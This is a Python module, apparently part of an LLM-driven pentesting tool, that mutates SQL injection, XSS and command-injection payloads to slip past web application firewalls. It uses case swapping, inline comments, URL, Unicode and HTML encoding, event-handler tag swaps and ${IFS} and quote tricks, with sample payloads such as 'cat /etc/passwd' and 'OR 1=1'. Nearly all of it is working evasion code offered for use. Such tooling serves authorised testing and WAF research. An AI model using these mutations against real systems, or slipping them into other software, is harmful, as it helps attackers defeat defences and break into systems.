"""
Payload Mutator — Deterministic semantic-preserving payload mutations for WAF bypass.

Implements the 7 core mutation operators from WAF-A-MoLE (OWASP) research, plus
encoding chains. Each mutation is a composable pure function that preserves the
payload's semantic behavior while changing its syntactic representation.

The ReflectionEngine calls mutate_payload() to generate concrete variants instead
of relying solely on LLM imagination for encoding tricks.

Reference: WAF-A-MoLE: Evading ML-based WAFs (Demetrio et al., 2020)
"""
import random
import re
import urllib.parse
from typing import Callable, Dict, List, Optional, Tuple


# ── SQL keyword sets for targeted mutations ──

SQL_KEYWORDS = {
    "SELECT", "UNION", "INSERT", "UPDATE", "DELETE", "DROP", "FROM", "WHERE",
    "AND", "OR", "ORDER", "GROUP", "BY", "HAVING", "LIMIT", "JOIN", "INTO",
    "VALUES", "SET", "CREATE", "ALTER", "TABLE", "NULL", "LIKE", "BETWEEN",
    "EXISTS", "CASE", "WHEN", "THEN", "ELSE", "END", "AS", "ON", "NOT", "IN",
    "SLEEP", "BENCHMARK", "WAITFOR", "DELAY", "IF", "CHAR", "CONCAT",
}

# ── Mutation operator implementations ──


def mutate_case_swap(payload: str) -> str:
    """Randomly swap case of SQL/HTML keywords.

    SELECT → sElEcT, UNION → uNiOn
    """
    words = payload.split()
    result = []
    for word in words:
        if word.upper() in SQL_KEYWORDS:
            swapped = "".join(
                c.upper() if random.random() > 0.5 else c.lower()
                for c in word
            )
            result.append(swapped)
        else:
            result.append(word)
    return " ".join(result)


def mutate_whitespace_comment(payload: str) -> str:
    """Replace spaces with SQL comment notation.

    UNION SELECT → UNION/**/SELECT
    """
    alternatives = ["/**/", "%09", "%0a", "%0d", "%0b"]
    replacement = random.choice(alternatives)
    # Only replace spaces between SQL keywords, not inside strings
    return re.sub(r"(?<=\w)\s+(?=\w)", replacement, payload)


def mutate_comment_injection(payload: str) -> str:
    """Insert inline comments within SQL keywords.

    SELECT → SEL/**/ECT, UNION → UN/**/ION
    """
    for keyword in SQL_KEYWORDS:
        if keyword in payload.upper():
            # Find the keyword (case-insensitive) and inject comment at midpoint
            pattern = re.compile(re.escape(keyword), re.IGNORECASE)
            match = pattern.search(payload)
            if match:
                word = match.group()
                mid = len(word) // 2
                mutated = word[:mid] + "/**/" + word[mid:]
                payload = payload[:match.start()] + mutated + payload[match.end():]
                break  # One injection per call to avoid over-mutation
    return payload


def mutate_integer_encoding(payload: str) -> str:
    """Replace integer literals with equivalent expressions.

    1 → 2-1, 0 → FALSE, 1 → TRUE, 5 → 0x05
    """
    def replace_int(match):
        n = int(match.group())
        strategies = [
            f"{n + 1}-1",
            f"({n + 2}-2)",
            f"0x{n:02x}",
        ]
        if n == 0:
            strategies.append("FALSE")
        elif n == 1:
            strategies.append("TRUE")
        return random.choice(strategies)

    # Only replace standalone integers (not inside function names or hex)
    return re.sub(r"(?<![a-zA-Z0-9x])(\d+)(?![a-zA-Z0-9])", replace_int, payload)


def mutate_operator_swap(payload: str) -> str:
    """Swap SQL operators with equivalents.

    AND → &&, OR → ||, = → LIKE, <> → !=
    """
    swaps = [
        (r"\bAND\b", "&&"),
        (r"\bOR\b", "||"),
        (r"\b=\b", " LIKE "),
        (r"\bNOT\b", "!"),
    ]
    swap = random.choice(swaps)
    return re.sub(swap[0], swap[1], payload, flags=re.IGNORECASE, count=1)


def mutate_logical_invariant(payload: str) -> str:
    """Add always-true conditions that change structure without altering results.

    ' OR 1=1 → ' OR 1=1 AND 1 LIKE 1
    """
    invariants = [
        " AND 1 LIKE 1",
        " AND 2>1",
        " OR 0=0 AND 1=1",
        " AND TRUE",
    ]
    return payload + random.choice(invariants)


def mutate_url_encode(payload: str) -> str:
    """URL-encode special characters."""
    return urllib.parse.quote(payload, safe="")


def mutate_double_url_encode(payload: str) -> str:
    """Double URL-encode — bypasses single-decode WAFs."""
    return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")


def mutate_unicode_encode(payload: str) -> str:
    """Replace characters with Unicode escape sequences.

    < → \\u003c, > → \\u003e, ' → \\u0027
    """
    unicode_map = {
        "<": "\\u003c", ">": "\\u003e", "'": "\\u0027", '"': "\\u0022",
        "(": "\\u0028", ")": "\\u0029", "/": "\\u002f", "\\": "\\u005c",
        ";": "\\u003b", "=": "\\u003d", " ": "\\u0020",
    }
    result = []
    for c in payload:
        if c in unicode_map and random.random() > 0.3:
            result.append(unicode_map[c])
        else:
            result.append(c)
    return "".join(result)


def mutate_html_entity(payload: str) -> str:
    """Replace characters with HTML entity equivalents.

    < → &lt;, > → &gt;, ' → &#39;
    """
    entity_map = {
        "<": "&lt;", ">": "&gt;", "'": "&#39;", '"': "&quot;",
        "&": "&amp;", "/": "&#47;", "(": "&#40;", ")": "&#41;",
    }
    result = []
    for c in payload:
        if c in entity_map and random.random() > 0.4:
            result.append(entity_map[c])
        else:
            result.append(c)
    return "".join(result)


def mutate_mysql_versioned_comment(payload: str) -> str:
    """Wrap SQL keywords in MySQL versioned comments.

    SELECT → /*!50000SELECT*/
    """
    versions = ["50000", "50001", "40100", "40000"]
    for keyword in SQL_KEYWORDS:
        pattern = re.compile(r"\b" + re.escape(keyword) + r"\b", re.IGNORECASE)
        match = pattern.search(payload)
        if match:
            word = match.group()
            ver = random.choice(versions)
            mutated = f"/*!{ver}{word}*/"
            payload = payload[:match.start()] + mutated + payload[match.end():]
            break
    return payload


# ── XSS-specific mutations ──


def mutate_xss_tag_swap(payload: str) -> str:
    """Replace blocked XSS tags with alternatives.

    <script> → <img src=x onerror=...>, <svg/onload=...>
    """
    alt_tags = [
        "<img src=x onerror={}>",
        "<svg/onload={}>",
        "<details open ontoggle={}>",
        "<body onload={}>",
        "<input autofocus onfocus={}>",
        "<marquee onstart={}>",
        "<video src=x onerror={}>",
    ]
    # Extract the JS payload from common patterns
    js_match = re.search(r"<script[^>]*>(.*?)</script>", payload, re.IGNORECASE | re.DOTALL)
    if js_match:
        js_code = js_match.group(1).strip()
        template = random.choice(alt_tags)
        return template.format(js_code)

    # Try replacing alert with alternatives
    for func in ("alert", "confirm", "prompt", "print"):
        if func in payload.lower():
            alternatives = ["confirm", "prompt", "print", "console.log"]
            replacement = random.choice([a for a in alternatives if a != func])
            return re.sub(func, replacement, payload, flags=re.IGNORECASE, count=1)

    return payload


def mutate_xss_encoding(payload: str) -> str:
    """Encode XSS payloads using String.fromCharCode or atob."""
    # Simple encoding: wrap alert(1) style payloads
    match = re.search(r"(alert|confirm|prompt)\(([^)]*)\)", payload)
    if match:
        func = match.group(1)
        arg = match.group(2) or "1"
        # String.fromCharCode encoding
        char_codes = ",".join(str(ord(c)) for c in f"{func}({arg})")
        return payload[:match.start()] + f"eval(String.fromCharCode({char_codes}))" + payload[match.end():]
    return payload


# ── Command Injection mutations ──


def mutate_cmd_space_bypass(payload: str) -> str:
    """Replace spaces in command injection payloads.

    cat /etc/passwd → cat${IFS}/etc/passwd
    """
    alternatives = ["${IFS}", "$IFS", "%09", "{,}"]
    replacement = random.choice(alternatives)
    return payload.replace(" ", replacement, 1)


def mutate_cmd_quote_insertion(payload: str) -> str:
    """Insert quotes within command names to bypass keyword filters.

    cat → c'a't, whoami → w'h'o'a'm'i
    """
    # Find first command-like word
    match = re.match(r"([a-z]{2,})", payload)
    if match:
        cmd = match.group(1)
        # Insert quotes at random positions
        positions = sorted(random.sample(range(1, len(cmd)), min(2, len(cmd) - 1)))
        parts = []
        prev = 0
        for pos in positions:
            parts.append(cmd[prev:pos])
            prev = pos
        parts.append(cmd[prev:])
        quoted = "'".join(parts)
        return quoted + payload[match.end():]
    return payload


def mutate_cmd_wildcard(payload: str) -> str:
    """Replace path components with wildcards.

    /etc/passwd → /???/??ss??, /bin/cat → /???/c?t
    """
    def wildcardify(path_match):
        path = path_match.group()
        parts = path.split("/")
        result = []
        for part in parts:
            if part and len(part) > 1 and random.random() > 0.3:
                # Replace some chars with ?
                wildcarded = "".join(
                    "?" if random.random() > 0.5 and c.isalpha() else c
                    for c in part
                )
                result.append(wildcarded)
            else:
                result.append(part)
        return "/".join(result)

    return re.sub(r"/[a-z/]+", wildcardify, payload)


# ── Mutation pipeline ──

# All available mutation functions organized by category
SQLI_MUTATIONS: List[Callable] = [
    mutate_case_swap,
    mutate_whitespace_comment,
    mutate_comment_injection,
    mutate_integer_encoding,
    mutate_operator_swap,
    mutate_logical_invariant,
    mutate_mysql_versioned_comment,
]

XSS_MUTATIONS: List[Callable] = [
    mutate_xss_tag_swap,
    mutate_xss_encoding,
    mutate_html_entity,
    mutate_unicode_encode,
]

CMDI_MUTATIONS: List[Callable] = [
    mutate_cmd_space_bypass,
    mutate_cmd_quote_insertion,
    mutate_cmd_wildcard,
]

ENCODING_MUTATIONS: List[Callable] = [
    mutate_url_encode,
    mutate_double_url_encode,
    mutate_unicode_encode,
    mutate_html_entity,
]

ALL_MUTATIONS: List[Callable] = (
    SQLI_MUTATIONS + XSS_MUTATIONS + CMDI_MUTATIONS + ENCODING_MUTATIONS
)


def detect_payload_type(payload: str) -> str:
    """Heuristically detect payload type for targeted mutation selection."""
    p = payload.upper()
    if any(kw in p for kw in ("SELECT", "UNION", "INSERT", "DROP", "' OR", "1=1", "SLEEP(")):
        return "sqli"
    if any(kw in p for kw in ("<SCRIPT", "<IMG", "<SVG", "ONERROR", "ONLOAD", "ALERT(", "XSS")):
        return "xss"
    if any(kw in p for kw in ("; ", "| ", "$(", "`", "/ETC/PASSWD", "WHOAMI", "/BIN/")):
        return "cmdi"
    return "generic"


def mutate_payload(
    payload: str,
    count: int = 5,
    payload_type: str = None,
) -> List[Tuple[str, str]]:
    """Generate mutated variants of a payload.

    Args:
        payload: Original payload string
        count: Number of variants to generate
        payload_type: Force a type ("sqli", "xss", "cmdi") or auto-detect

    Returns:
        List of (mutated_payload, mutation_description) tuples
    """
    if not payload_type:
        payload_type = detect_payload_type(payload)

    # Select mutations appropriate for the payload type
    mutation_pool: List[Callable]
    if payload_type == "sqli":
        mutation_pool = SQLI_MUTATIONS + ENCODING_MUTATIONS
    elif payload_type == "xss":
        mutation_pool = XSS_MUTATIONS + ENCODING_MUTATIONS
    elif payload_type == "cmdi":
        mutation_pool = CMDI_MUTATIONS + ENCODING_MUTATIONS
    else:
        mutation_pool = ALL_MUTATIONS

    variants = []
    seen = {payload}

    for _ in range(count * 3):  # Over-generate to account for duplicates
        if len(variants) >= count:
            break

        # Apply 1-3 random mutations in sequence (composable pipeline)
        chain_len = random.randint(1, 3)
        chain = random.sample(mutation_pool, min(chain_len, len(mutation_pool)))

        mutated = payload
        descriptions = []
        for mutation_fn in chain:
            try:
                mutated = mutation_fn(mutated)
                descriptions.append(mutation_fn.__name__.replace("mutate_", ""))
            except Exception:
                continue

        if mutated != payload and mutated not in seen:
            seen.add(mutated)
            desc = " + ".join(descriptions)
            variants.append((mutated, desc))

    return variants
